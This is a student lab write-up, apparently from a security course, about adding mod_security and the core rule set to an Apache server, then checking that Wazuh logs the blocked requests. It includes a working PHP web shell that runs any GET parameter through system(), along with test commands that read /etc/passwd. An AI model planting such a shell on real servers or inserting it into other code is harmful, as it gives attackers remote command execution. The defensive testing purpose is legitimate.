# Navigation
* [Overview](#overview)
* [Objectives](#objectives)
* [Completing the lab](#completing-the-lab)
    * [Part 01 - Adding mod_security, the core rule set and php to web01](#part-01---adding-mod_security-the-core-rule-set-and-php-to-web01)
    * [Part 02 - Testing malicious HTTP requests against web01](#part-02---testing-malicious-http-requests-against-web01)
* [Deliverables](#deliverables)
## Overview
In this [lab](https://github.com/user-attachments/files/19091586/SEC-350.Lab.5.1.Wazuh.WAF.pdf), I modified web01 by adding a web application firewall (WAF). The Wazuh agent should currently be able to forward Apache error logs so a good deal of the work is already done. After configuring the WAF, I then ran malicious HTTP requests against web01 to see how our WAF performs.

## Objectives
* Add mod_security and PHP to web01
* Integrating a PHP file into web01
* Running some malicious commands against web01 to verify mod_security is working correctly

## Completing the lab
### Part 01 - Adding mod_security, the core rule set and php to web01

To start this lab, I went to fw01, and configured a connection between the WAN and DMZ networks for completing some software updates. I did this by running the following commands:

```
# Set a temporary network rule to allow traffic between the DMZ and the WAN
set firewall name WAN-to-DMZ rule 1 action accept
set firewall name WAN-to-DMZ rule 1 state establish enabled
set firewall name DMZ-to-WAN rule 999 action accept
set firewall name DMZ-to-WAN rule 999 source address 172.16.50.3

# Commit and save changes
commit
save
```

From here I went and installed mod_security on web01, and the various other dependencies by running the command `sudo yum install mod_security mod_security_crs php php-common php-opcache php-cli php-gd php-curl php-mysqlnd -y`. With these installed, I went back to fw01 and ran the commands to delete the temporary rule I set up:

```
# Remove the temporary firewall rule
delete firewall rule name WAN-to-DMZ rule 999

# Commit and save changes
commit
save
```

I then went back to web01, and ran the following commands to ensure that I had installed mod_security:

```
# Restart Apache
sudo systemctl restart httpd

# Check that HTTP has mod_security installed 
sudo httpd | grep security2
sudo -i 
cd /var/log/httpd
head -n20 error_log | grep ModSecurity
```

I took a screenshot of the output for my first deliverable:

![image](https://github.com/user-attachments/assets/ad2f3dd9-37a2-412d-ba87-abd105325c95)

After this I went to rw01, and went to curl my webserver. To do this I first had to install the curl command. I did this with the following commands:

```
# Install curl functionality on rw01
sudo apt upgrade
sudo apt update
sudo apt install curl -y

# Curl the webserver
curl http://172.16.50.3
```

I took a screenshot of this for my second deliverable:

![image](https://github.com/user-attachments/assets/4ab520ac-0599-43aa-a9bc-1389a1a4104d)

### Part 02 - Testing malicious HTTP requests against web01

I then went back to web01, and created an index.php file with the following content:

```
<html>
<body>
<form method="GET" name="<?php echo basename($_SERVER['PHP_SELF']); ?>">
<input type="TEXT" name="cmd" autofocus id="cmd" size="80">
<input type="SUBMIT" value="Execute">
</form>
<pre>
<?php
    if(isset($_GET['cmd']))
    {
        system($_GET['cmd'] . ' 2>&1');
    }
?>
</pre>
</body>
</html>
```

After changing the extension of index.html, I rebooted Apache, and then connected to my webpage. Here I typed in `/sbin/ifconfig` and hit execute. I took a screenshot for my third deliverable:

![image](https://github.com/user-attachments/assets/15601992-0236-4796-85b7-0ce2a9c60466)

I then tried to run the command `cat /etc/passwd`, and took a screenshot for my fourth deliverable:

![image](https://github.com/user-attachments/assets/8f481cc4-9f2e-4e99-841f-c60a14656b24)

I then went to web01, made sure to navigate to my `/var/log/httpd` directory, and found the log for deliverable 04 by running the command `cat error_log | grep /etc/passwd`. I took a screenshot for my fifth deliverable.

![image](https://github.com/user-attachments/assets/63f48bfc-6c36-4573-b45e-0b0adfb81d67)

Finally, I went and found the log within Wazuh, and took a screenshot for my sixth deliverable:

![image](https://github.com/user-attachments/assets/9bdb1640-f429-41a3-9308-adee695cf27d)

<!--Back to Top button-->
<p align="center";>
<a href="#"><img alt="Static Badge" src="https://img.shields.io/badge/Back%20to%20Top%20-%20Back%20to%20Top?style=flat&color=%23555"></a>
</p>

